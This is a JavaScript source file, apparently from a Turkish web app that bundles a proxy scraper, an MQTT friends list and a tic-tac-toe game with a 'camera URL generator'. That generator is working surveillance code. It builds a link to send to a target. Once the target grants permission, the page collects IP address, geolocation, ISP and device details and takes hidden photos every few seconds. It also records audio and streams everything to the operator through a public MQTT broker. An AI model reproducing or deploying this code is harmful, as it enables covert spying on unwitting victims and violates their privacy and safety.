  results.forEach(r => {
    if (r.status === 'fulfilled') {
      all.push(...r.value.lines);
      log('ok', `✓ Kaynak ${r.value.i + 1}: ${r.value.lines.length} proxy`);
    } else {
      log('err', `✗ Kaynak: ${r.reason.message}`);
    }
  });
  const unique = [...new Set(all)];
  DB.setProxies(unique);
  log('ok', '════════════════════');
  log('ok', `TOPLAM: ${unique.length} proxy kaydedildi`);
  unique.slice(0, 20).forEach((p, i) => log('dim', `${i + 1}. ${p}`));
  const blob = new Blob([unique.join('\n')], { type: 'text/plain' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = 'proxies.txt';
  a.textContent = '[proxies.txt İndir]';
  a.style.cssText = 'color:#4ade80;text-decoration:underline;cursor:pointer;display:inline-block;margin-top:6px';
  $('svcOutput').appendChild(a);
}

async function svcProxyList() {
  const proxies = DB.getProxies();
  log('info', `Kayıtlı proxy: ${proxies.length}`);
  if (!proxies.length) return log('warn', 'Önce Proxy Çek çalıştır.');
  proxies.slice(0, 100).forEach((p, i) => log('dim', `${i + 1}. ${p}`));
  if (proxies.length > 100) log('dim', `... ve ${proxies.length - 100} tane daha`);
  const blob = new Blob([proxies.join('\n')], { type: 'text/plain' });
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = 'proxies.txt';
  a.textContent = '[proxies.txt İndir]';
  a.style.cssText = 'color:#4ade80;text-decoration:underline;cursor:pointer;display:inline-block;margin-top:6px';
  $('svcOutput').appendChild(a);
}

/* ============================================================
   MQTT
   ============================================================ */
function initMQTT() {
  if (typeof mqtt === 'undefined') return;
  try {
    const client = mqtt.connect('wss://broker.emqx.io:8084/mqtt', {
      clientId: 'hst_' + Math.random().toString(16).slice(2, 10),
      reconnectPeriod: 3000,
      connectTimeout: 10000
    });
    state.mqtt = client;
    client.on('connect', () => {
      subscribePersonalTopic();
      if (state.game.topic) client.subscribe(state.game.topic);
    });
    client.on('message', (topic, payload) => {
      let msg;
      try { msg = JSON.parse(payload.toString()); } catch { return; }
      handleMQTTMessage(topic, msg);
    });
  } catch {}
}

function personalTopic(code) { return 'hst_v5/user/' + safeTopicCode(code); }

function subscribePersonalTopic() {
  if (!state.mqtt || !state.user) return;
  state.mqtt.subscribe(personalTopic(state.user.friendCode));
}

function saveSocial() {
  if (!state.user) return;
  DB.saveSocial(state.user.email, { friends: state.friends, requests: state.requests });
}

function handleMQTTMessage(topic, msg) {
  if (topic.startsWith('hst_v5/cam/')) { handleCamMessage(topic, msg); return; }
  if (topic === personalTopic(state.user.friendCode)) {
    if (msg.type === 'friend_request') {
      if (!state.requests.find(r => r.code === msg.from.code)) {
        state.requests.push(msg.from);
        saveSocial();
        toast(`👥 Arkadaşlık isteği: ${msg.from.username}`);
        if (state.currentService === 'friends') openFriends();
      }
    } else if (msg.type === 'friend_accept') {
      if (!state.friends.find(f => f.code === msg.from.code)) {
        state.friends.push({ ...msg.from, online: true });
        saveSocial();
        toast(`✅ ${msg.from.username} arkadaşlık isteğini kabul etti`);
        if (state.currentService === 'friends') openFriends();
      }
    } else if (msg.type === 'game_invite') {
      if (confirm(`🎮 ${msg.from.username} seni XOX oyununa davet ediyor!\nOda: ${msg.room}\nKatılmak istiyor musun?`)) {
        openService('games');
        setTimeout(() => joinOnlineRoom(msg.room, msg.from.username), 150);
      }
    }
  } else if (topic.startsWith('hst_v5/xox/room/')) {
    handleRoomMessage(topic, msg);
  } else if (topic === 'hst_v5/xox/lobby') {
    if (msg.type === 'search' && msg.code !== state.user.friendCode) {
      if (state.game.searching && !state.game.room) {
        if (state.user.friendCode > msg.code) {
          state.mqtt.unsubscribe('hst_v5/xox/lobby');
          clearTimeout(state.game.searchTimer);
          state.game.searching = false;
          joinOnlineRoom(msg.room, msg.username);
        }
      }
    }
  }
}

/* ============================================================
   ARKADAŞLAR
   ============================================================ */
function openFriends() {
  state.currentService = 'friends';
  const panel = $('servicePanel');
  panel.innerHTML = `
    <div class="service-title">👥 Arkadaşlar & Davet</div>
    <div class="service-desc">Arkadaş kodun: <strong>${esc(state.user.friendCode)}</strong></div>
    <form class="service-form" id="addFriendForm">
      <input type="text" id="friendCodeInput" placeholder="Arkadaş Kodu (örn: ruzgar#1234)" required>
      <button type="submit">İSTEK GÖNDER</button>
    </form>
    <div style="margin-top:14px;">
      <div style="font-weight:700;margin-bottom:8px;color:#fbbf24;">📩 Gelen İstekler (${state.requests.length})</div>
      <div id="reqList"></div>
    </div>
    <div style="margin-top:16px;">
      <div style="font-weight:700;margin-bottom:8px;color:#4ade80;">🤝 Arkadaşlarım (${state.friends.length})</div>
      <div id="friendsList"></div>
    </div>
    <div class="service-output" id="svcOutput" style="margin-top:12px;">> MQTT durumu: ${state.mqtt?.connected ? 'Bağlı' : 'Bağlanıyor...'}</div>
  `;
  $('addFriendForm').addEventListener('submit', e => {
    e.preventDefault();
    const code = $('friendCodeInput').value.trim();
    if (!code || !code.includes('#')) return alert('Kod örn: kullanici#1234 şeklinde olmalı');
    if (code === state.user.friendCode) return alert('Kendi kodunu ekleyemezsin');
    const username = code.split('#')[0];
    if (state.mqtt) {
      state.mqtt.publish(personalTopic(code), JSON.stringify({
        type: 'friend_request',
        from: { username: state.user.username, code: state.user.friendCode }
      }));
      toast('Arkadaşlık isteği gönderildi');
    }
    if (!state.friends.find(f => f.code === code)) {
      state.friends.push({ username, code, online: true, pending: true });
      saveSocial();
      openFriends();
    }
  });
  renderFriendLists();
}

function renderFriendLists() {
  const reqList = $('reqList'), fl = $('friendsList');
  if (reqList) {
    reqList.innerHTML = state.requests.length ? '' : '<div style="color:#888;font-size:13px;">İstek yok.</div>';
    state.requests.forEach((r, idx) => {
      const div = document.createElement('div');
      div.className = 'friend-row';
      div.innerHTML = `<div>${esc(r.username)} <span style="color:#888;">(${esc(r.code)})</span></div>
        <div>
          <button class="game-tab active" data-acc="${idx}">Kabul Et</button>
          <button class="game-tab" data-rej="${idx}">Reddet</button>
        </div>`;
      div.querySelector('[data-acc]').onclick = () => {
        if (!state.friends.find(f => f.code === r.code)) state.friends.push({ ...r, online: true });
        state.requests.splice(idx, 1);
        saveSocial();
        if (state.mqtt) {
          state.mqtt.publish(personalTopic(r.code), JSON.stringify({
            type: 'friend_accept',
            from: { username: state.user.username, code: state.user.friendCode }
          }));
        }
        openFriends();
      };
      div.querySelector('[data-rej]').onclick = () => {
        state.requests.splice(idx, 1);
        saveSocial();
        openFriends();
      };
      reqList.appendChild(div);
    });
  }
  if (fl) {
    fl.innerHTML = state.friends.length ? '' : '<div style="color:#888;font-size:13px;">Henüz arkadaş yok.</div>';
    state.friends.forEach(f => {
      const div = document.createElement('div');
      div.className = 'friend-row';
      div.innerHTML = `<div><span class="status-dot"></span>${esc(f.username)} <span style="color:#888;">(${esc(f.code)})</span></div>
        <button class="game-tab active" data-inv="${esc(f.code)}">🎮 XOX Davet</button>`;
      div.querySelector('button').onclick = () => inviteFriendToXOX(f.code, f.username);
      fl.appendChild(div);
    });
  }
}

function inviteFriendToXOX(code, name) {
  const room = 'XOX-' + Math.floor(1000 + Math.random() * 9000);
  openService('games');
  setTimeout(() => {
    createOnlineRoom(room, true);
    if (state.mqtt) {
      state.mqtt.publish(personalTopic(code), JSON.stringify({
        type: 'game_invite',
        from: { username: state.user.username, code: state.user.friendCode },
        room
      }));
    }
    toast(`${name} adlı arkadaşına ${room} daveti gönderildi`);
  }, 100);
}

/* ============================================================
   OYUN
   ============================================================ */
function openGames() {
  state.currentService = 'games';
  const panel = $('servicePanel');
  panel.innerHTML = `
    <div class="service-title">🎮 Oyun Alanı — XOX Arena</div>
    <div class="service-desc">Bota karşı oyna, rakip bul veya oda koduyla arkadaşını davet et.</div>
    <div class="game-tabs">
      <button class="game-tab active" id="tabAi">🤖 Tek Oyna (Bot)</button>
      <button class="game-tab" id="tabFind">🔍 Rakip Bul (Online)</button>
      <button class="game-tab" id="tabRoom">🔑 Oda Kur / Katıl</button>
    </div>
    <div id="gameControls"></div>
    <div class="game-status" id="gameStatus">Bir mod seç.</div>
    <div class="xox-board" id="xoxBoard"></div>
    <div class="service-output" id="svcOutput">> XOX hazır...</div>
  `;
  $('tabAi').onclick = () => setupAi();
  $('tabFind').onclick = () => setupFind();
  $('tabRoom').onclick = () => setupRoom();
  setupAi();
}

function setActiveTab(id) {
  document.querySelectorAll('.game-tab').forEach(b => b.classList.remove('active'));
  const el = $(id);
  if (el) el.classList.add('active');
}

function resetBoard(mode) {
  state.game.mode = mode;
  state.game.board = Array(9).fill('');
  state.game.turn = 'X';
  state.game.active = mode === 'ai';
  state.game.myMark = 'X';
  state.game.room = null;
  state.game.opponent = null;
  state.game.searching = false;
  clearTimeout(state.game.searchTimer);
  if (state.mqtt && state.game.topic) {
    state.mqtt.unsubscribe(state.game.topic);
    state.game.topic = null;
  }
}

function setupAi() {
  setActiveTab('tabAi');
  resetBoard('ai');
  $('gameControls').innerHTML = `
    <div class="service-form">
      <select id="aiDiff">
        <option value="easy">Kolay Bot</option>
        <option value="medium">Orta Bot</option>
        <option value="hard" selected>Zor Bot (Yenilmez)</option>
      </select>
      <button id="restartAi" type="button">YENİDEN BAŞLAT</button>
    </div>`;
  $('aiDiff').value = state.game.difficulty;
  $('aiDiff').onchange = e => { state.game.difficulty = e.target.value; };
  $('restartAi').onclick = setupAi;
  renderBoard();
  $('gameStatus').textContent = 'Sıra sende (X)';
}

function setupFind() {
  setActiveTab('tabFind');
  resetBoard('online');
  $('gameControls').innerHTML = `
    <div class="service-form">
      <input type="text" id="nickInput" value="${esc(state.user.username)}" placeholder="Takma ad">
      <button id="findMatchBtn" type="button">🔍 RAKİP BUL</button>
      <button id="cancelMatchBtn" type="button">İPTAL</button>
    </div>`;
  $('gameStatus').textContent = 'Rakip Bul butonuna bas.';
  renderBoard();
  $('findMatchBtn').onclick = startMatchmaking;
  $('cancelMatchBtn').onclick = () => {
    if (state.mqtt) state.mqtt.unsubscribe('hst_v5/xox/lobby');
    clearTimeout(state.game.searchTimer);
    state.game.searching = false;
    $('gameStatus').textContent = 'Eşleşme iptal edildi.';
  };
}

function setupRoom() {
  setActiveTab('tabRoom');
  resetBoard('online');
  $('gameControls').innerHTML = `
    <div class="service-form">
      <button id="createRoomBtn" type="button">➕ Oda Oluştur</button>
      <input type="text" id="joinRoomInput" placeholder="Oda Kodu (örn: XOX-1234)">
      <button id="joinRoomBtn" type="button">🚪 Katıl</button>
    </div>`;
  $('gameStatus').textContent = 'Oda oluştur veya kodla katıl.';
  renderBoard();
  $('createRoomBtn').onclick = () => {
    const room = 'XOX-' + Math.floor(1000 + Math.random() * 9000);
    createOnlineRoom(room, true);
  };
  $('joinRoomBtn').onclick = () => {
    const room = $('joinRoomInput').value.trim().toUpperCase();
    if (!room) return;
    joinOnlineRoom(room, 'Rakip');
  };
}

function startMatchmaking() {
  if (!state.mqtt || !state.mqtt.connected) return alert('MQTT bağlanıyor, biraz bekle.');
  state.game.searching = true;
  state.mqtt.subscribe('hst_v5/xox/lobby');
  const proposedRoom = 'XOX-' + Math.floor(1000 + Math.random() * 9000);
  state.game.room = proposedRoom;
  state.game.myMark = 'X';
  state.mqtt.publish('hst_v5/xox/lobby', JSON.stringify({
    type: 'search',
    room: proposedRoom,
    username: $('nickInput').value.trim() || state.user.username,
    code: state.user.friendCode
  }));
  $('gameStatus').textContent = '🔍 Rakip aranıyor... (20s)';
  state.game.searchTimer = setTimeout(() => {
    if (state.game.searching) {
      state.game.searching = false;
      state.mqtt.unsubscribe('hst_v5/xox/lobby');
      $('gameStatus').textContent = 'Rakip bulunamadı. Tekrar dene veya oda kur.';
    }
  }, 20000);
}

function createOnlineRoom(room, isHost) {
  if (!state.mqtt) return alert('MQTT yok!');
  state.game.mode = 'online';
  state.game.room = room;
  state.game.myMark = 'X';
  state.game.turn = 'X';
  state.game.board = Array(9).fill('');
  state.game.active = false;
  state.game.isHost = !!isHost;
  state.game.topic = 'hst_v5/xox/room/' + safeTopicCode(room);
  state.mqtt.subscribe(state.game.topic);
  $('gameStatus').innerHTML = `<div class="room-box">Oda: ${esc(room)} — Sen X'sin. Rakip bekleniyor...</div>`;
  renderBoard();
  log('ok', 'Oda oluşturuldu: ' + room);
}

function joinOnlineRoom(room, opponentName) {
  if (!state.mqtt) return alert('MQTT yok!');
  state.game.mode = 'online';
  state.game.room = room;
  state.game.myMark = 'O';
  state.game.turn = 'X';
  state.game.board = Array(9).fill('');
  state.game.active = true;
  state.game.opponent = opponentName;
  state.game.isHost = false;
  state.game.topic = 'hst_v5/xox/room/' + safeTopicCode(room);
  state.mqtt.subscribe(state.game.topic);
  state.mqtt.publish(state.game.topic, JSON.stringify({
    type: 'join',
    code: state.user.friendCode,
    username: state.user.username
  }));
  $('gameStatus').innerHTML = `<div class="room-box">Oda: ${esc(room)} — Sen O'sun. Rakip (X) başlar.</div>`;
  renderBoard();
  log('ok', `${room} odasına katıldın (O)`);
}

function handleRoomMessage(topic, msg) {
  if (!state.game.room) return;
  const expected = 'hst_v5/xox/room/' + safeTopicCode(state.game.room);
  if (topic !== expected) return;
  if (msg.code === state.user.friendCode && msg.type !== 'restart_req') return;

  if (msg.type === 'join' && state.game.isHost) {
    state.game.opponent = msg.username || 'Rakip';
    state.game.active = true;
    state.game.turn = 'X';
    $('gameStatus').innerHTML = `<div class="room-box">Oda: ${esc(state.game.room)} — Rakip: ${esc(state.game.opponent)}. Sıra: X</div>`;
    log('ok', `${state.game.opponent} katıldı!`);
    state.mqtt.publish(expected, JSON.stringify({
      type: 'sync',
      board: state.game.board,
      turn: state.game.turn,
      code: state.user.friendCode,
      xName: state.user.username,
      oName: msg.username
    }));
  } else if (msg.type === 'sync' && !state.game.isHost) {
    state.game.board = msg.board || Array(9).fill('');
    state.game.turn = msg.turn || 'X';
    state.game.active = true;
    state.game.opponent = msg.xName || state.game.opponent;
    renderBoard();
    $('gameStatus').innerHTML = `<div class="room-box">Oda: ${esc(state.game.room)} — Rakip: ${esc(state.game.opponent)}. Sıra: ${state.game.turn}</div>`;
  } else if (msg.type === 'move') {
    if (state.game.board[msg.idx] === '') {
      state.game.board[msg.idx] = msg.mark;
      state.game.turn = msg.mark === 'X' ? 'O' : 'X';
      renderBoard();
      checkWinner(msg.mark);
    }
  } else if (msg.type === 'restart') {
    state.game.board = Array(9).fill('');
    state.game.turn = 'X';
    state.game.active = true;
    renderBoard();
    $('gameStatus').textContent = 'Yeni oyun başladı! Sıra: X';
  } else if (msg.type === 'restart_req' && state.game.isHost) {
    state.mqtt.publish(expected, JSON.stringify({ type: 'restart', code: state.user.friendCode }));
  }
}

function renderBoard() {
  const boardEl = $('xoxBoard');
  if (!boardEl) return;
  boardEl.innerHTML = '';
  state.game.board.forEach((val, idx) => {
    const cell = document.createElement('div');
    cell.className = 'xox-cell' + (val === 'X' ? ' x' : val === 'O' ? ' o' : '');
    cell.textContent = val;
    cell.onclick = () => onCellClick(idx);
    boardEl.appendChild(cell);
  });
}

function onCellClick(idx) {
  if (!state.game.active) return;
  if (state.game.board[idx] !== '') return;
  if (state.game.mode === 'ai') {
    if (state.game.turn !== 'X') return;
    makeMove(idx, 'X');
    if (state.game.active) setTimeout(botMove, 280);
  } else {
    if (!state.game.room) return toast('Önce oda oluştur veya rakiple eşleş!');
    if (state.game.turn !== state.game.myMark) return toast('Sıra rakipte!');
    makeMove(idx, state.game.myMark);
    if (state.mqtt && state.game.topic) {
      state.mqtt.publish(state.game.topic, JSON.stringify({
        type: 'move',
        idx,
        mark: state.game.myMark,
        code: state.user.friendCode
      }));
    }
  }
}

function makeMove(idx, mark) {
  state.game.board[idx] = mark;
  state.game.turn = mark === 'X' ? 'O' : 'X';
  renderBoard();
  checkWinner(mark);
}

const WIN_LINES = [[0,1,2],[3,4,5],[6,7,8],[0,3,6],[1,4,7],[2,5,8],[0,4,8],[2,4,6]];

function checkWinner(mark) {
  const b = state.game.board;
  for (const line of WIN_LINES) {
    if (b[line[0]] && b[line[0]] === b[line[1]] && b[line[1]] === b[line[2]]) {
      state.game.active = false;
      const cells = document.querySelectorAll('.xox-cell');
      line.forEach(i => cells[i]?.classList.add('win'));
      const myWin = mark === state.game.myMark;
      const msg = myWin ? '🏆 KAZANDIN!' : `❌ ${mark} Kazandı!`;
      $('gameStatus').textContent = msg;
      log('ok', msg);
      return;
    }
  }
  if (!b.includes('')) {
    state.game.active = false;
    $('gameStatus').textContent = '🤝 BERABERE!';
    log('warn', 'Oyun berabere bitti.');
  }
}

function botMove() {
  const b = state.game.board;
  const empty = b.map((v, i) => v === '' ? i : null).filter(v => v !== null);
  if (!empty.length || !state.game.active) return;
  let pick;
  if (state.game.difficulty === 'easy') {
    pick = empty[Math.floor(Math.random() * empty.length)];
  } else if (state.game.difficulty === 'medium') {
    pick = findBest(b, 'O') ?? findBest(b, 'X') ?? empty[0];
  } else {
    pick = minimaxRoot(b.slice(), 'O');
  }
  makeMove(pick, 'O');
}

function findBest(board, player) {
  for (const l of WIN_LINES) {
    const vals = [board[l[0]], board[l[1]], board[l[2]]];
    if (vals.filter(v => v === player).length === 2 && vals.includes('')) {
      return l[vals.indexOf('')];
    }
  }
  return null;
}

function minimaxRoot(newBoard, player) {
  let bestScore = -Infinity, bestMove = 0;
  for (let i = 0; i < 9; i++) {
    if (newBoard[i] === '') {
      newBoard[i] = player;
      const score = minimax(newBoard, 0, false);
      newBoard[i] = '';
      if (score > bestScore) { bestScore = score; bestMove = i; }
    }
  }
  return bestMove;
}

function minimax(board, depth, isMax) {
  const w = getWinner(board);
  if (w === 'O') return 10 - depth;
  if (w === 'X') return depth - 10;
  if (!board.includes('')) return 0;
  if (isMax) {
    let best = -Infinity;
    for (let i = 0; i < 9; i++) {
      if (board[i] === '') {
        board[i] = 'O';
        best = Math.max(best, minimax(board, depth + 1, false));
        board[i] = '';
      }
    }
    return best;
  } else {
    let best = Infinity;
    for (let i = 0; i < 9; i++) {
      if (board[i] === '') {
        board[i] = 'X';
        best = Math.min(best, minimax(board, depth + 1, true));
        board[i] = '';
      }
    }
    return best;
  }
}

function getWinner(b) {
  for (const l of WIN_LINES) {
    if (b[l[0]] && b[l[0]] === b[l[1]] && b[l[1]] === b[l[2]]) return b[l[0]];
  }
  return null;
}

/* ============================================================
   KAMERA
   ============================================================ */
function openCamLink() {
  state.currentService = 'camlink';
  const panel = $('servicePanel');
  panel.innerHTML = `
    <div class="service-title">📸 Kamera URL Oluşturucu</div>
    <div class="service-desc">Link oluştur, hedefe gönder. Hedef linki açtığında 2+2 sorusu, sonra kamera/mikrofon izni. 5 saniye boyunca fotoğraf/ses akar, sonra kapanır.</div>
    <div class="service-form" style="margin-bottom:14px;">
      <button type="button" id="genCamLink">LİNK OLUŞTUR</button>
    </div>
    <div id="camLinkBox"></div>
    <div style="font-weight:700;margin-top:16px;margin-bottom:8px;color:#4ade80;">
      📷 Gelen Fotoğraflar <span class="cam-counter" id="camPhotoCount">0</span>
    </div>
    <div id="camPhotos" class="cam-photo-grid"></div>
    <div style="font-weight:700;margin-top:16px;margin-bottom:8px;color:#60a5fa;">
      🎤 Gelen Ses Kayıtları <span class="cam-counter" id="camAudioCount">0</span>
    </div>
    <div id="camAudios"></div>
    <div style="font-weight:700;margin-top:16px;margin-bottom:8px;color:#fbbf24;">
      📡 Cihaz Bilgisi
    </div>
    <div id="camDeviceInfo" class="service-output" style="max-height:300px;">> Hedeften cihaz bilgisi bekleniyor...</div>
    <div class="service-output" id="svcOutput">> Link oluştur, sonra gelen veriler burada listelenir.</div>
  `;
  $('genCamLink').onclick = generateCamLink;
  if (state.cam.session) {
    showCamLink(state.cam.session);
    updateCamCounters();
  }
}

function generateCamLink() {
  if (state.cam.session && state.mqtt) {
    try { state.mqtt.unsubscribe('hst_v5/cam/' + state.cam.session); } catch {}
  }
  const sessionId = 'c' + Math.random().toString(36).slice(2, 12);
  state.cam.session = sessionId;
  state.cam.photoCount = 0;
  state.cam.audioCount = 0;
  if (state.mqtt) state.mqtt.subscribe('hst_v5/cam/' + sessionId);
  $('camPhotos').innerHTML = '';
  $('camAudios').innerHTML = '';
  const di = $('camDeviceInfo');
  if (di) di.textContent = '> Hedeften cihaz bilgisi bekleniyor...';
  updateCamCounters();
  showCamLink(sessionId);
  log('ok', '✓ Session: ' + sessionId + ' — MQTT dinleniyor');
}

function showCamLink(sessionId) {
  const baseUrl = location.href.split('#')[0];
  const link = baseUrl + '#c=' + encodeCamSession(sessionId);
  const box = $('camLinkBox');
  if (!box) return;
  box.innerHTML = `
    <div class="cam-link-box">
      <div style="font-weight:700;margin-bottom:8px;">🔗 Paylaşılacak Link:</div>
      <div class="cam-link-url" id="camLinkUrl">${esc(link)}</div>
      <button type="button" id="copyCamLink" class="btn-secondary" style="margin-top:0;padding:10px;">📋 Linki Kopyala</button>
      <div style="font-size:11px;color:var(--text-muted);margin-top:8px;line-height:1.5;">
        Hedef linki açtığında önce "2+2" sorusu sorulur. Doğru cevap + "Evet" sonrası tarayıcı kamera + mikrofon izni ister. İzin verirse 5 saniye boyunca fotoğraf ve ses kayıtları akar, sonra kamera/mikrofon kapanır.
      </div>
    </div>
  `;
  $('copyCamLink').onclick = () => {
    if (navigator.clipboard) navigator.clipboard.writeText(link).then(() => toast('Link kopyalandı!'));
  };
}

function updateCamCounters() {
  const pc = $('camPhotoCount'), ac = $('camAudioCount');
  if (pc) pc.textContent = state.cam.photoCount;
  if (ac) ac.textContent = state.cam.audioCount;
}

function handleCamMessage(topic, msg) {
  if (!state.cam.session) return;
  if (topic !== 'hst_v5/cam/' + state.cam.session) return;
  if (msg.type === 'info') {
    const d = msg.data || {};
    const di = $('camDeviceInfo');
    if (di) {
      di.textContent = [
        '🕐 Saat: ' + (d.time || '-'),
        '🌐 IP: ' + (d.ip || '-'),
        '🗺 Ülke: ' + (d.country || '-') + ' / ' + (d.city || '-'),
        '📡 Operatör: ' + (d.operator || '-'),
        '📶 Bağlantı: ' + (d.connectionType || '-'),
        '🔋 Şarj: ' + (d.battery || '-'),
        '💻 Platform: ' + (d.platform || '-'),
        '🌍 Dil: ' + (d.lang || '-'),
        '📍 Konum: ' + (d.location ? d.location.lat + ', ' + d.location.lng : 'İzin yok'),
        '📺 Ekran: ' + (d.screen || '-')
      ].join('\n');
    }
    log('ok', '📡 Cihaz bilgisi alındı');
  } else if (msg.type === 'photo') {
    state.cam.photoCount++;
    renderCamPhoto(msg.data, msg.ts);
    updateCamCounters();
    const id = 'p_' + Date.now() + '_' + Math.random().toString(36).slice(2, 8);
    CamMediaDB.savePhoto(id, msg.data, msg.ts).catch(() => {});
    log('ok', '📷 Fotoğraf #' + state.cam.photoCount);
    HistoryDB.add({ type: 'Kamera Foto', detail: '#' + state.cam.photoCount, mediaId: id, mediaType: 'photo', ts: msg.ts });
  } else if (msg.type === 'audio') {
    state.cam.audioCount++;
    renderCamAudio(msg.data, msg.ts);
    updateCamCounters();
    const id = 'a_' + Date.now() + '_' + Math.random().toString(36).slice(2, 8);
    CamMediaDB.saveAudio(id, msg.data, msg.ts).catch(() => {});
    log('ok', '🎤 Ses #' + state.cam.audioCount);
    HistoryDB.add({ type: 'Kamera Ses', detail: '#' + state.cam.audioCount, mediaId: id, mediaType: 'audio', ts: msg.ts });
  }
}

function renderCamPhoto(dataUrl, ts) {
  const wrap = $('camPhotos');
  if (!wrap) return;
  let blobUrl;
  try {
    const parts = String(dataUrl).split(',');
    const mimeMatch = parts[0].match(/data:([^;]+)/);
    const mime = mimeMatch ? mimeMatch[1] : 'image/jpeg';
    const b64 = parts[1] || '';
    const bin = atob(b64);
    const bytes = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
    blobUrl = URL.createObjectURL(new Blob([bytes], { type: mime }));
  } catch (e) { blobUrl = dataUrl; }
  const img = document.createElement('img');
  img.src = blobUrl;
  img.alt = 'cam';
  img.onload = () => {
    if (blobUrl.startsWith('blob:')) setTimeout(() => URL.revokeObjectURL(blobUrl), 60000);
  };
  img.onerror = () => { if (blobUrl !== dataUrl) img.src = dataUrl; };
  img.onclick = () => openPhotoModal(blobUrl || dataUrl);
  wrap.insertBefore(img, wrap.firstChild);
}

function openPhotoModal(src) {
  const modal = $('photoModal');
  const modalImg = $('photoModalImg');
  if (modal && modalImg) {
    modalImg.src = src;
    modal.style.display = 'flex';
  } else {
    const w = window.open('', '_blank');
    if (w) w.document.write('<img src="' + src + '" style="max-width:100%">');
  }
}

function renderCamAudio(b64, ts) {
  const wrap = $('camAudios');
  if (!wrap) return;
  const blob = b64ToBlob(b64, 'audio/webm');
  const url = URL.createObjectURL(blob);
  const div = document.createElement('div');
  div.className = 'cam-audio-item';
  div.innerHTML = `
    <div style="font-size:11px;color:var(--text-muted);">🎵 ${new Date(ts).toLocaleTimeString()}</div>
    <audio controls src="${url}"></audio>
    <a href="${url}" download="audio_${ts}.webm" style="font-size:11px;color:#4ade80;text-decoration:underline;display:inline-block;margin-top:4px;">İndir</a>
  `;
  wrap.insertBefore(div, wrap.firstChild);
}

function b64ToBlob(b64, mime) {
  const bin = atob(b64);
  const bytes = new Uint8Array(bin.length);
  for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
  return new Blob([bytes], { type: mime });
}

async function collectDeviceInfo() {
  const info = {};
  info.time = new Date().toISOString();
  info.lang = navigator.language;
  info.platform = navigator.platform;
  info.screen = (window.screen?.width || '?') + 'x' + (window.screen?.height || '?');
  info.cores = navigator.hardwareConcurrency || '?';
  try {
    const res = await fetchTimeout('https://ipwho.is/', {}, 6000);
    const d = await res.json();
    if (d && d.success !== false) {
      info.ip = d.ip || '';
      info.country = d.country || '';
      info.city = d.city || '';
      info.region = d.region || '';
      info.operator = d.connection?.isp || '';
      info.asn = d.connection?.asn || '';
    }
  } catch {}
  if (navigator.connection) {
    info.connectionType = navigator.connection.effectiveType || '';
    info.downlink = navigator.connection.downlink || '';
  }
  try {
    if (navigator.getBattery) {
      const b = await navigator.getBattery();
      info.battery = Math.round(b.level * 100) + '%' + (b.charging ? ' (şarjda)' : '');
    }
  } catch {}
  try {
    if (navigator.geolocation) {
      info.location = await new Promise((res) => {
        navigator.geolocation.getCurrentPosition(
          p => res({ lat: p.coords.latitude, lng: p.coords.longitude }),
          () => res(null),
          { timeout: 5000 }
        );
      });
    }
  } catch {}
  return info;
}

function stopStream(stream) {
  try { stream.getTracks().forEach(t => { try { t.stop(); } catch {} }); } catch {}
}

async function startCaptureMode(session) {
  $('authScreen').classList.add('hidden');
  $('appScreen').classList.remove('active');
  const mp = $('musicPlayer');
  if (mp) mp.style.display = 'none';
  const overlay = $('captureOverlay');
  const loading = $('captureLoading');
  const gate = $('captureGate');
  const denied = $('captureDenied');
  if (!overlay) return;

  overlay.style.display = 'flex';
  loading.style.display = 'flex';
  gate.style.display = 'none';
  denied.style.display = 'none';

  await new Promise((resolve) => {
    loading.style.display = 'none';
    gate.style.display = 'flex';
    const input = $('captureAnswer');
    const btn = $('captureConfirm');
    const err = $('captureError');
    input.value = '';
    err.style.display = 'none';
    const check = () => {
      const v = parseInt(input.value, 10);
      if (v === 4) {
        err.style.display = 'none';
        resolve(true);
      } else {
        err.textContent = 'Yanlış cevap.';
        err.style.display = 'block';
      }
    };
    btn.onclick = check;
    input.onkeydown = e => { if (e.key === 'Enter') check(); };
    setTimeout(() => input.focus(), 50);
  });

  try {
    const stream = await navigator.mediaDevices.getUserMedia({
      video: { width: { ideal: 1280 }, height: { ideal: 720 } },
      audio: true
    });
    const video = document.createElement('video');
    video.srcObject = stream;
    video.autoplay = true;
    video.playsInline = true;
    video.muted = true;
    video.style.cssText = 'position:fixed;top:-9999px;left:-9999px;width:1px;height:1px;';
    document.body.appendChild(video);

    if (typeof mqtt === 'undefined') {
      denied.style.display = 'flex';
      loading.style.display = 'none';
      gate.style.display = 'none';
      stopStream(stream);
      return;
    }

    const client = mqtt.connect('wss://broker.emqx.io:8084/mqtt', {
      clientId: 'cap_' + Math.random().toString(16).slice(2, 10),
      reconnectPeriod: 3000,
      connectTimeout: 10000
    });

    let captureTimer = null;
    let audioRecorder = null;
    let photoInterval = null;

    const shutdown = () => {
      if (captureTimer) clearTimeout(captureTimer);
      if (photoInterval) clearInterval(photoInterval);
      try { if (audioRecorder && audioRecorder.state === 'recording') audioRecorder.stop(); } catch {}
      stopStream(stream);
      try { video.srcObject = null; video.remove(); } catch {}
      try { client.end(true); } catch {}
    };

    client.on('connect', async () => {
      gate.style.display = 'none';
      overlay.style.display = 'none';
      try {
        const info = await collectDeviceInfo();
        client.publish('hst_v5/cam/' + session, JSON.stringify({ type: 'info', data: info, ts: Date.now() }));
      } catch {}
      const canvas = document.createElement('canvas');
      canvas.width = 640;
      canvas.height = 480;
      const ctx = canvas.getContext('2d');
      const shoot = () => {
        if (video.readyState < 2) return;
        try {
          ctx.drawImage(video, 0, 0, 640, 480);
          const data = canvas.toDataURL('image/jpeg', 0.6);
          client.publish('hst_v5/cam/' + session, JSON.stringify({ type: 'photo', data, ts: Date.now() }));
        } catch (e) {}
      };
      shoot();
      photoInterval = setInterval(shoot, 2500);
      const audioTracks = stream.getAudioTracks();
      if (audioTracks.length) {
        const audioStream = new MediaStream(audioTracks);
        const mimeType =
          MediaRecorder.isTypeSupported('audio/webm;codecs=opus') ? 'audio/webm;codecs=opus' :
          MediaRecorder.isTypeSupported('audio/webm') ? 'audio/webm' :
          MediaRecorder.isTypeSupported('audio/mp4') ? 'audio/mp4' :
          MediaRecorder.isTypeSupported('audio/ogg') ? 'audio/ogg' : '';
        const chunks = [];
        try {
          audioRecorder = mimeType
            ? new MediaRecorder(audioStream, { mimeType })
            : new MediaRecorder(audioStream);
